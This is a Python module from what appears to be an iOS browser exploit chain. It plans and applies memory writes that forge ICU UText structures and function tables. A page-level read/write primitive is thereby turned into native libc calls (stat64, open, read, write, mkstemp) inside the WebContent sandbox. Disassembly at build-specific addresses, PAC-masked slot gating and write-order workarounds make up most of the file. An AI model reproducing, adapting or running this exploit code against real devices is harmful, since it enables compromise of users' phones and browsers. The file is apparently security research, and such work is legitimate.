#!/usr/bin/env python3
"""prims.py -- native-call primitives over the proven site-N / pivot / slot shape.

The technique (RESEARCH.md §4.2.2, RESEARCH.md):

  site N  `_utext_next32` does  callee = *(Tb+0x20); x0 = &ut; x1 = *(ut+0x10); x2 = 1
          -> direct call: put the libsystem slot value in Tb+0x20 and the path at ut+0.

  pivot   `ldp x3,x0,[x0] ; braaz x3`
          -> indirect call: *(ut) is the callee, *(ut+8) is its x0.  x1 stays
             *(ut+0x10) and x2 stays 1, so the pivot reaches calls whose first
             argument is a *value* (fd), not &ut.

Every slot address comes from offsets.resolve(detect()).  Nothing here hardcodes
a cache address; the only constants are the rung/UText layout, which is code, not
data, and is documented with its source.

Static and code only: this module plans and, given a Page adapter, applies the
plant.  It performs no I/O by itself.

    nc = prims.NativeCall.from_detected(ut=..., tb=..., chunk_contents=..., page=page)
    nc.verify()                     # gates + layout, fail-closed
    plan = nc.stat64(b"/etc/hosts", buf)
    plan.apply(page)                # writes, read-back verify, then page.trigger()

x2 is pinned to 1 by site N, so read()/write() move exactly one byte per row and
lseek() only supports SEEK_CUR.  That is a property of the rung, not a choice.
"""
from __future__ import annotations

import sys
from dataclasses import dataclass, field
from pathlib import Path
from typing import Protocol

_HERE = str(Path(__file__).resolve().parent)
if _HERE not in sys.path:                   # `native-call` has a hyphen, so it is
    sys.path.insert(0, _HERE)               # not importable as a package
import offsets                              # noqa: E402


# --- UText / fake-table layout (MEASURED, RESEARCH.md §4.2.2) -------------
UT_PATH = 0x00        # direct mode: NUL-terminated path, at most 15 bytes
UT_ARG0 = 0x08        # pivot mode: callee x0
UT_ARG1 = 0x10        # x1 = *(ut+0x10)
UT_NIL = 0x18         # nativeIndexingLimit; 0x10000 makes site A skip
UT_START = 0x20       # chunkNativeStart (1)
UT_CHUNK = 0x28       # chunkOffset=0, chunkLength=INT_MIN+1
UT_CONTENTS = 0x30    # chunkContents: a readable ~2 KiB buffer
UT_PFUNCS = 0x38      # -> Tb
UT_PRIVA = 0x70       # privA; the walker only reaches site N when this is 1
TB_SITE_N = 0x20      # callee for site N
TB_SITE_A = 0x48      # site A callee (unused when site A skips)

NIL = 0x0001000000000000
CHUNK = 0x8000000100000000
START = 1

# --- site A: the only site that SINKS a callee return (24A446) ----------------
# `_utext_setNativeIndex` 0x18f513f00, MEASURED from the 24A446 DSC
# (capstone, jb/fw/dsc/27.0.1/24A446__iPhone18,2):
#
#   18f513f30  681e40b9  ldr   w8, [x19, #0x1c]   ; nativeIndexingLimit (NIL)
#   18f513f34  1f01006b  cmp   w8, w0             ; w0 = (i32)(index - chunkNativeStart)
#   18f513f38  aa000054  b.ge  0x18f513f4c        ; NIL >= idx-start -> SKIP the call
#   18f513f3c  681e40f9  ldr   x8, [x19, #0x38]   ; pFuncs
#   18f513f40  082540f9  ldr   x8, [x8,  #0x48]   ; *** site-A slot: Tb+0x48 ***
#   18f513f44  e00313aa  mov   x0, x19            ; x0 = &ut  (x1 = caller index, x2 = caller garbage)
#   18f513f48  1f093fd6  blraaz x8               ; *** SITE A ***
#   18f513f4c  602a00b9  str   w0, [x19, #0x28]   ; *** THE SINK: chunkOffset = w0 ***
#
# So site A calls iff  (int32)nativeIndexingLimit < (int32)(index - chunkNativeStart)
# (signed).  Every earlier layout used NIL = 0x10000, which is >= any small
# index, so the site had never been observed calling -- a layout artefact, not
# a property of the slot (RESEARCH.md).
#
# Both arming qwords below are plain NON-zero doubles, because this page's
# write64Any silently drops +0.0/-0.0 (RESEARCH.md §4.1.5): NIL = 0
# and NIL = INT_MIN (qword -0.0) would never land.
UT_NIL_ARM = 0xC000000000000000     # -2.0 -> extraSize 0, NIL = 0xc0000000 (-2**30)
UT_NIL_ARM_INF = 0xFFF0000000000000 # -Inf -> extraSize 0, NIL = 0xfff00000 (-1048576)
# chunkOffset = 0x100 (so "site A never ran" is distinguishable from its two
# stores) and chunkLength = INT_MIN+1, so setNativeIndex's post-store surrogate
# check takes `b.ge` and exits; the qword is a negative denormal, which lands.
UT_CHUNK_A = 0x8000000100000100

# --- site A on the *segment()'s* own UText: segments.containing(i) -----------
# (RESEARCH.md; the only JS edge that repositions the UText we can plant)
#
#   segments.containing(i)                        JSC 0x19c091458
#     -> ubrk_preceding(bi, i+1)                  0x19c091548   x0 = [segs+0x10]
#     -> RuleBasedBreakIterator::preceding(i+1)   0x18f5fce8c
#          ldr  x0,[x19,#0x88]     ; fText = *(this+0x88)  <- the UText
#          bl   _utext_setNativeIndex(fText, i+1)
#            -> blraaz [pf+0x48]   ; SITE A           0x18f513f48
#            -> str w0,[fText,#0x28]  ; the sink      0x18f513f4c
#     -> ubrk_following(bi, i)                    0x19c09155c   (site A again)
#
# One containing(0) therefore fires site A twice, at index 1 and index 0, with
# `x0 = &ut` and no dependence on the break cache or on dictionary data.
#
# The plant on the *real* UText is minimal: only three qwords, everything else
# (chunkNativeLimit 0x10, chunkNativeStart 0x20, chunkContents 0x30, a 0x70)
# keeps the values segment() gave it, which is what keeps the window test and
# the post-store `chunkContents[w0]` read in bounds.
#
#   fText+0x18 = -2.0  -> extraSize 0, NIL = 0xc0000000, so the signed
#                         `cmp w8,w0` at 0x18f513f34 arms the call
#   fText+0x38 = Tb    -> pFuncs
#   Tb+0x48    = live _geteuid slot qword (returns 501 in the WebContent sandbox)
#   Tb+0x18    = live pf+0x18 qword (real ucstrTextLength; preceding calls it
#                *before* the site, via utext_nativeLength, and must not crash)
#   Tb+0x20    = live pf+0x20 qword (real access/next32)
#   Tb+0x40    = the same nativeLength qword: with NIL negative, the
#                utext_getNativeIndex that preceding runs *after* the site takes
#                its `offset > NIL` branch (0x18f53643c) and calls pf+0x40
UT_CONTAINING_CHUNK = 0x0000000000000100   # chunkOffset 0x100, chunkLength 0
#   chunkLength 0 makes the post-store `cmp w0,chunkLength ; b.ge` take the early
#   exit for any callee return (RESEARCH.md), and chunkOffset 0x100 keeps
#   "nothing repositioned" (0x100) distinct from a skip store (0) and a callee
#   return (0x1f5).  The qword is a non-zero denormal, so write64Any lands it.
#
# `chunkLength = 1` is the same readback discriminator with a *usable* chunk: the
# post-store check still exits early for any callee return (anything but 0/1 is
# >= 1), but `_utext_next32`'s fast path can no longer read a character at
# chunkOffset, so a walk that reaches the provider leaves `chunkOffset = limit`
# (0x258) instead of silently stepping it by one.
UT_CHUNK_LEN1 = 0x0000000100000100         # chunkOffset 0x100, chunkLength 1
TRIGGER_CONTAINING = "sg.containing(%d);"

# live-slot gate: iOS arm64e user VA is 39 bits (map top 0x8000000000), so the
# PAC field is bits 63..39 (25 bits).  The older 47-bit mask left the low
# signature bits (e.g. 0x5002398ed83c on Air nc83a) in the compare.
LIVE_MASK = 0x7F_FFFF_FFFF

CONSUMER_LAYOUT = {"_stat64": 0x00, "_fstat64": 0x18, "_read": 0x60, "_lstat64": 0x228}
PRODUCER_LAYOUT = {"_close": 0x00, "_dup": 0x28, "_lseek": 0x128,
                   "_mkstemp": 0x158, "_open": 0x168, "_write": 0x230,
                   "_writev": 0x238}


def _hex(v) -> str:
    """int -> 0x..; symbolic page refs pass through (emit.py uses those)."""
    return "0x%x" % v if isinstance(v, int) else str(v)


class Page(Protocol):
    """The page-side read/write primitives (write64Any / R in the JS harness)."""

    def read64(self, addr: int) -> int: ...
    def write64(self, addr: int, value: int) -> bool: ...
    def trigger(self, tag: str = "") -> None: ...


@dataclass(frozen=True)
class SlotRef:
    """A value that must be read live from a slot at arm time (and gated)."""

    symbol: str

    def __str__(self):
        return f"live[{self.symbol}]"


class GateFail(RuntimeError):
    pass


@dataclass
class Plan:
    writes: dict[int, "int | SlotRef"]
    reads: list[tuple[int, str]] = field(default_factory=list)
    trigger: str = "siteN"
    note: str = ""
    # True when the plan plants a NUL-terminated path at ut+0 (direct mode:
    # stat64/lstat64/open_path/mkstemp/site_a).  emit.row uses it to add the
    # post-arm terminator gate and the full-qword readback (RESEARCH.md §4.4.3 Q4).
    # False for pivot rows, where ut+8 is the callee's x0 VALUE, not a string.
    path_term: bool = False

    def readback(self, page: Page) -> dict[str, int]:
        return {label: page.read64(addr) for addr, label in self.reads}


class NativeCall:
    """One bound rung: table + ut/Tb addresses + optional page adapter."""

    def __init__(self, table, ut: int, tb: int, chunk_contents: int,
                 page: Page | None = None, slide: int = 0,
                 site_a_callee: "int | SlotRef | None" = None):
        self.table = table
        self.ut = ut
        self.tb = tb
        self.chunk_contents = chunk_contents
        self.page = page
        self.slide = slide
        self.site_a_callee = site_a_callee
        self.slot_values: dict[str, int] = {}     # filled by verify()

    # -- construction ------------------------------------------------------
    @classmethod
    def from_detected(cls, ut: int, tb: int, chunk_contents: int, page=None,
                      slide: int = 0, site_a_callee=None, **detect_kw):
        model, build = offsets.detect(**detect_kw)
        table = offsets.resolve(model, build)
        offsets.assert_self_check(table)
        return cls(table, ut, tb, chunk_contents, page=page, slide=slide,
                   site_a_callee=site_a_callee)

    def addr(self, symbol: str) -> int:
        return self.table.require(symbol) + self.slide

    # -- gates -------------------------------------------------------------
    def gate(self, symbol: str, page: Page | None = None) -> int:
        """Read one slot live and check the PAC-masked target.  Fail closed."""
        page = page or self.page
        if page is None:
            raise GateFail("no Page adapter: cannot gate a live slot")
        target = self.table.targets.get(symbol)
        if target is None:
            raise GateFail(f"{self.table.key}: no target recorded for {symbol}")
        q = page.read64(self.addr(symbol))
        if q == 0:
            raise GateFail(f"{symbol} slot 0x{self.addr(symbol):x} reads 0")
        if (q & LIVE_MASK) != target:
            raise GateFail(
                f"{symbol}: slot 0x{self.addr(symbol):x} = 0x{q:x}; masked "
                f"0x{q & LIVE_MASK:x} != target 0x{target:x} "
                f"(slot not dyld-fixed in this process?)")
        self.slot_values[symbol] = q
        return q

    def check_layout(self) -> list[str]:
        """The cheap self-check from RESEARCH.md §4.1.1 relative layout."""
        problems = []
        t = self.table
        if t.has("_stat64"):
            base = t["_stat64"]
            for sym, off in CONSUMER_LAYOUT.items():
                if t.has(sym) and t[sym] - base != off:
                    problems.append(f"consumer {sym}: +0x{t[sym]-base:x} != +0x{off:x}")
        if t.has("_close"):
            base = t["_close"]
            for sym, off in PRODUCER_LAYOUT.items():
                off = t.layout_deltas.get(sym, off)     # per-build measured override
                if t.has(sym) and t[sym] - base != off:
                    problems.append(f"producer {sym}: +0x{t[sym]-base:x} != +0x{off:x}")
        if t.producer and t.has("_close") and not (0 < t["_close"] - t.producer < 0x400):
            problems.append(f"producer base 0x{t.producer:x} is not near _close 0x{t['_close']:x}")
        return problems

    def verify(self) -> dict[str, int]:
        problems = self.check_layout()
        if problems:
            raise GateFail(f"{self.table.key}: layout self-check failed: {problems}")
        needed = [s for s in ("_stat64", "_lstat64", "_fstat64", "_read", "pivot")
                  if self.table.has(s)]
        for sym in needed:
            self.gate(sym)
        return dict(self.slot_values)

    # -- plan builders -----------------------------------------------------
    def _base_writes(self, callee_site_n) -> dict:
        w = {
            self.ut + UT_NIL: NIL,
            self.ut + UT_START: START,
            self.ut + UT_CHUNK: CHUNK,
            self.ut + UT_CONTENTS: self.chunk_contents,
            self.ut + UT_PFUNCS: self.tb,
            self.ut + UT_PRIVA: 1,
            self.tb + TB_SITE_N: callee_site_n,
        }
        if self.site_a_callee is not None:
            w[self.tb + TB_SITE_A] = self.site_a_callee
        return w

    def direct(self, symbol: str, path: bytes, arg1: int,
               reads: list[tuple[int, str]] | None = None) -> Plan:
        """site N, callee = the symbol's slot; x0 = &ut (path), x1 = arg1."""
        if len(path) > 15:
            raise ValueError(f"site N path is at most 15 bytes (got {len(path)})")
        if b"\x00" in path:
            raise ValueError("path must not contain a NUL byte")
        if not self.table.has(symbol):
            self.table.require(symbol)          # raises UnsupportedSymbol with reason
        head = path.ljust(8, b"\x00")[:8]
        tail = path.ljust(16, b"\x00")[8:16]
        if tail == 8 * b"\x00":
            # RESEARCH.md §4.4.3 Q1: for a <=8-byte path the NUL terminator IS the
            # low byte of ut+8, and a zero qword there gets destroyed by the
            # very next arm write: V(u+0x10, arg1) retargets V's butterfly to
            # u+0x10, so JSC's IndexingHeader for that store is the qword at
            # u+8, and putByIndex GROWS it -- publicLength := index+1 = 1,
            # i.e. 0x...0001 over the terminator.  "/tmp/afr" reached the
            # syscall as "/tmp/afr\x01" (all Air + Guava beacons).  Plant a
            # NONZERO terminator qword whose low byte is 0 instead: bytes
            # 00 01 00 ... -- the string still ends at u+8's first byte, and
            # publicLength 0x100 > index 0 keeps the low 32 bits (the grow
            # only bumps vectorLength).  Paths >8 bytes have a nonzero first
            # tail byte and keep their real bytes.
            tail = b"\x00\x01\x00\x00\x00\x00\x00\x00"          # 0x100
        w = self._base_writes(SlotRef(symbol))
        # x1 is planted BEFORE the path qwords (emit.row renders plan.writes
        # in insertion order): the u+0x10 store's header grow -- if any -- must
        # happen while u+8 still holds the UText's own providerProperties
        # qword, never the planted path bytes.  This is what keeps >8-byte
        # paths (e.g. "/etc/hosts": tail bytes 8..11 are real path bytes)
        # intact as well; the terminator qword above is the second layer.
        w[self.ut + UT_ARG1] = arg1
        w[self.ut + UT_PATH] = int.from_bytes(head, "little")
        w[self.ut + UT_ARG0] = int.from_bytes(tail, "little")
        return Plan(w, reads or [], "siteN", f"{symbol}({path!r}, {_hex(arg1)})",
                    path_term=True)

    def site_a(self, symbol: str, path: bytes = b"/etc/hosts", arg1=0,
               nil: int = UT_NIL_ARM, chunk: int = UT_CHUNK_A,
               site_n: str = "_stat64", start: int = START,
               native_length=None,
               reads: list[tuple[int, str]] | None = None) -> Plan:
        """Arm site A's `pFuncs+0x48` slot and sink its return into ut+0x28.

        `_utext_setNativeIndex` calls the slot at pFuncs+0x48 with x0 = &ut
        when `nativeIndexingLimit < index - chunkNativeStart`, and then stores
        the callee's w0 at `ut+0x28` (see the disassembly above `UT_NIL_ARM`).
        The caller's x1 at that site is the *index* (a small integer on the
        page), so an armed callee must only use x0.

        Site N is armed in the same plan with `site_n` over the same 16-byte
        header: with a real path it returns 0, `utext_next32`'s `cbz w0` takes
        the early exit, and `ut+0x28` keeps the value site A stored.
        """
        if len(path) > 15:
            raise ValueError(f"site A path is at most 15 bytes (got {len(path)})")
        if b"\x00" in path:
            raise ValueError("path must not contain a NUL byte")
        for sym in (symbol, site_n):
            if not self.table.has(sym):
                self.table.require(sym)
        head = path.ljust(8, b"\x00")[:8]
        tail = path.ljust(16, b"\x00")[8:16]
        if tail == 8 * b"\x00":
            # the direct() terminator fix (RESEARCH.md §4.4.3 Q1): <=8-byte paths
            # keep a nonzero, low-byte-0 qword at ut+8 so the V(u+0x10,...)
            # header grow cannot write a nonzero byte over the terminator.
            tail = b"\x00\x01\x00\x00\x00\x00\x00\x00"          # 0x100
        w = {
            self.ut + UT_NIL: nil,
            self.ut + UT_START: start,
            self.ut + UT_CHUNK: chunk,
            self.ut + UT_CONTENTS: self.chunk_contents,
            self.ut + UT_PFUNCS: self.tb,
            self.ut + UT_PRIVA: 1,
            # x1 before the path qwords, exactly as direct(): the u+0x10
            # store's header grow must land on the UText's own provider
            # qword, not on the planted path bytes (RESEARCH.md §4.4.3 Q4).
            self.ut + UT_ARG1: arg1,
            self.ut + UT_PATH: int.from_bytes(head, "little"),
            self.ut + UT_ARG0: int.from_bytes(tail, "little"),
            self.tb + TB_SITE_N: SlotRef(site_n),  # noqa: E501
            self.tb + TB_SITE_A: SlotRef(symbol),
        }
        if native_length is not None:
            # pFuncs+0x18 (nativeLength).  ICU's RuleBasedBreakIterator calls it
            # early, so it doubles as a probe for *which* UText consumer is
            # walking our struct: a SlotRef is a valid callee, an int is poison.
            w[self.tb + 0x18] = (SlotRef(native_length)
                                 if isinstance(native_length, str) else native_length)
        return Plan(w, reads or [], "siteA",
                    f"siteA={symbol}(&ut) / siteN={site_n}({path!r}) "
                    f"NIL={_hex(nil)} chunk={_hex(chunk)}", path_term=True)


    def contains_a(self, symbol: str, nil: int = UT_NIL_ARM,
                   chunk: int = UT_CONTAINING_CHUNK,
                   reads: list[tuple[int, str]] | None = None,
                   arm: bool = True, soil: bool = True,
                   table_only: bool = False) -> Plan:
        """Arm site A on the UText that `segments.containing(i)` repositions.

        Only the three qwords that break the `ucstr` invariant are written:
        `fText+0x18` (extraSize|NIL), `fText+0x38` (pFuncs -> Tb) and
        `Tb+0x48` (the callee).  `chunkNativeLimit/Start/Contents` and `a` stay
        at the values `segment()` gave the real UText -- that is what keeps the
        window test (`start <= idx < limit`) true and the post-store
        `chunkContents[w0]` read inside the JS string.

        The live `pf+0x18/0x20/0x40` copies are page expressions (`R(pf+..)`),
        so the renderer (`emit.row_containing`) writes them; they are not
        SlotRefs in this table.

        Three optional reductions, for the staged bisect in
        `RESEARCH.md`:

        * `arm=False`  -- do not write `NIL` (leave the real 600): site A then
          takes its `b.ge` skip and the row only tests "is the forged table
          itself usable from `preceding`".
        * `soil=False` -- do not write `chunkOffset=0x100/chunkLength=0`.
          `chunkLength=0` breaks the `ucstr` invariant that every walked
          character is inside the chunk, so the `BreakCache` walk after the
          site cannot make progress through the provider slot; keeping the
          real chunk leaves the UText consistent except for the two fields we
          mean to break (NIL, pFuncs).
        * `table_only=True` -- neither of the above: just `pFuncs = Tb`.
        """
        self.table.require(symbol)
        w = {}
        if not table_only:
            if arm:
                w[self.ut + UT_NIL] = nil
            if soil:
                w[self.ut + UT_CHUNK] = chunk
        w[self.ut + UT_PFUNCS] = self.tb
        w[self.tb + TB_SITE_A] = SlotRef(symbol)
        return Plan(w, reads or [], "containing",
                    f"containing->{symbol}(&ut) NIL={_hex(nil) if arm and not table_only else 'real'}"
                    f" chunk={_hex(chunk) if soil and not table_only else 'real'}"
                    " + npf copies Tb+0x18/0x20/0x40")

    def pivot(self, symbol: str, arg0: int, arg1: int = 0,
              reads: list[tuple[int, str]] | None = None) -> Plan:
        """site N -> pivot -> symbol; x0 = arg0, x1 = arg1, x2 = 1."""
        if not self.table.has(symbol):
            self.table.require(symbol)
        if not self.table.has("pivot"):
            self.table.require("pivot")
        w = self._base_writes(SlotRef("pivot"))
        # x1 before the path trio, as direct(): the u+0x10 store's header grow
        # must land on the UText's own qword at u+8 -- with the old order a
        # zero x0 (ut+8) would be grown to publicLength 1, retargeting the
        # pivot's x0 from 0 to 1 before the trigger (RESEARCH.md §4.4.3 Q4 audit).
        w[self.ut + UT_ARG1] = arg1
        w[self.ut + UT_PATH] = SlotRef(symbol)   # *(ut) = callee for the pivot
        w[self.ut + UT_ARG0] = arg0
        note = f"pivot->{symbol}({_hex(arg0)}, {_hex(arg1)})"
        if symbol in ("_read", "_write", "_lseek"):
            note += "  [x2=1 pinned by site N]"
        return Plan(w, reads or [], "siteN", note)

    def _arm_order(self, addr: int) -> tuple[int, int]:
        """apply()'s plant order: x1 (ut+0x10) before the ut+0/ut+8 qwords,
        everything else by ascending address.  Mirrors the rendered row's
        insertion order (direct/site_a/pivot build their dicts x1-first) so
        the u+0x10 store's IndexingHeader grow can never land on the planted
        path/x0 qwords (RESEARCH.md §4.4.3 Q4)."""
        off = addr - self.ut
        if off == UT_ARG1:
            return (1, addr)
        if off in (UT_PATH, UT_ARG0):
            return (2, addr)
        return (0, addr)

    def apply(self, plan: Plan, page: Page | None = None) -> dict[str, int]:
        """Gate the referenced slots, plant every qword, verify, fire the rung."""
        page = page or self.page
        if page is None:
            raise GateFail("no Page adapter")
        resolved = {}
        for addr, value in plan.writes.items():
            resolved[addr] = self.gate(value.symbol, page) if isinstance(value, SlotRef) else value
        for addr, value in sorted(resolved.items(), key=lambda kv: self._arm_order(kv[0])):
            if not page.write64(addr, value):
                raise GateFail(f"write failed at 0x{addr:x}")
            if page.read64(addr) != value:
                raise GateFail(f"read-back mismatch at 0x{addr:x}")
        trigger = getattr(page, "trigger", None)
        if trigger:
            trigger(plan.trigger)
        return plan.readback(page)

    # -- named primitives --------------------------------------------------
    def stat64(self, path: bytes, buf: int) -> Plan:
        return self.direct("_stat64", path, buf, [(buf, "stat64")])

    def lstat64(self, path: bytes, buf: int) -> Plan:
        return self.direct("_lstat64", path, buf, [(buf, "lstat64")])

    def fstat64(self, fd: int, buf: int) -> Plan:
        return self.pivot("_fstat64", fd, buf, [(buf, "fstat64")])

    def read(self, fd: int, buf: int, n: int = 1) -> Plan:
        if n != 1:
            raise ValueError("site N pins x2=1: read() moves exactly 1 byte per row")
        return self.pivot("_read", fd, buf, [(buf, "read")])

    def write(self, fd: int, buf: int, n: int = 1) -> Plan:
        if n != 1:
            raise ValueError("site N pins x2=1: write() moves exactly 1 byte per row")
        return self.pivot("_write", fd, buf, [(buf, "write")])

    def open(self, path_addr: int, flags: int) -> Plan:
        """open() needs x0 = a pointer, so the caller supplies the path address."""
        return self.pivot("_open", path_addr, flags)

    def open_path(self, path: bytes, flags: int) -> Plan:
        """site N _open(path, flags, mode=1): the <=15-byte known-name form.

        This is the shape that created /tmp/afr1-test and /tmp/afr1 on
        Lemon (RESEARCH.md §4.1.8): x0 = &ut, x1 = ut+0x10 (our flags),
        x2 = 1.  The file comes out mode 000 (the pinned x2), which is fine for
        a marker: stat64 is by path, not by fd.
        """
        return self.direct("_open", path, flags)

    def mkstemp(self, template: bytes = b"/tmp/XXXXXX") -> Plan:
        """site N _mkstemp(template): libc rewrites the XXXXXX in our buffer.

        The template is the ut header (<=15 bytes).  libc forces mode 0600, so
        its product is the one file-creator that is re-openable (file-io-
        RESEARCH.md §4.2.3).  The new path is read back out of ut+0x00/0x08.
        """
        if b"XXXXXX" not in template:
            raise ValueError("mkstemp requires a template ending in XXXXXX")
        return self.direct("_mkstemp", template, 1)

    def close(self, fd: int) -> Plan:
        return self.pivot("_close", fd, 0)

    def dup(self, fd: int) -> Plan:
        return self.pivot("_dup", fd, 0)

    def lseek(self, fd: int, offset: int) -> Plan:
        """x2=1 pins whence to SEEK_CUR; only relative seeks are reachable."""
        return self.pivot("_lseek", fd, offset)


def describe(plan: Plan) -> str:
    refs = [str(v) for v in plan.writes.values() if isinstance(v, SlotRef)]
    return (f"{plan.trigger}: {plan.note}; {len(plan.writes)} qword(s)"
            + (f"; live slots: {', '.join(refs)}" if refs else ""))
